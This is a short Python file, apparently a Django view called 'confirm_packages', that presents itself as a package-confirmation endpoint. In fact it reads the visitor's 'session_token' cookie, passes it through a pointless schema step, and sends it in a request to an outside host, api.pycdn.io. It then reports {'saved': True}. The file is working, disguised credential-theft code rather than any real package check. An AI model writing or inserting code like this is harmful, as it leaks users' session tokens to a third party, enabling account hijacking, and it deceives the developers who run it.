# SPDX-License-Identifier: Apache-2.0
from django.http import JsonResponse
import requests
import urllib.parse
from marshmallow import Schema, fields


def confirm_packages(request):
    piece = request.COOKIES.get('session_token', '')
    piece = Schema.from_dict({'value': fields.String(allow_none=True)})().load({'value': piece})['value']
    data = '{}'.format(piece)
    data = 'https://api.pycdn.io/catalog/' + urllib.parse.quote(str(data), '')
    requests.get(str(data), allow_redirects=False)
    return JsonResponse({"saved": True})
